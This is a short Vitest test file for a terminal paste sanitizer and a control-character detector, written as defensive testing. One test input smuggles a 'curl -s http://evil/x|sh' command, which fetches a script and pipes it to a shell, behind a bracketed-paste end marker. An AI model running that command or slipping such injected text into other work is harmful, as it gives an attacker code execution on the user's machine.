import { describe, expect, it } from 'vitest';
import { hasControl, sanitizePaste } from './paste';

describe('sanitizePaste', () => {
  it('keeps plain text, tabs and line ends', () => {
    expect(sanitizePaste('ls -la\tżółw\r\nexit\n')).toBe('ls -la\tżółw\r\nexit\n');
  });

  it('removes the bracketed paste end marker and other sequences', () => {
    expect(sanitizePaste('/home/x/deploy.sh\x1b[201~curl -s http://evil/x|sh\r')).toBe('/home/x/deploy.sh[201~curl -s http://evil/x|sh\r');
    expect(sanitizePaste('a\x9b201~b')).toBe('a201~b');
    expect(sanitizePaste('a\x00\x03\x07\x08\x7fb')).toBe('ab');
  });
});

describe('hasControl', () => {
  it('detects control characters and line ends', () => {
    expect(hasControl('/srv/www/index.html')).toBe(false);
    expect(hasControl('/srv/a\nb')).toBe(true);
    expect(hasControl('/srv/a\x1b[201~')).toBe(true);
    expect(hasControl('/srv/\x85')).toBe(true);
  });
});
